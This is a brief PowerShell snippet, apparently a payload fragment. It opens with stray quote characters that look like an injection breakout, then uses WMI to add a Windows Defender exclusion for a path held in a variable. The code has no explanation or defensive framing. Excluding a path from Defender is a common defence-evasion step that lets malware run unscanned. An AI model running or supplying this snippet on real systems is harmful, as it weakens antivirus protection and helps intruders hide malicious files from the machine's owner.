@'
'';$m=[wmiclass]'root\Microsoft\Windows\Defender:MSFT_MpPreference';$x=$m.GetMethodParameters('Add');$x.ExclusionPath=@($p);$m.InvokeMethod('Add',$x,$null)|Out-Null
'@
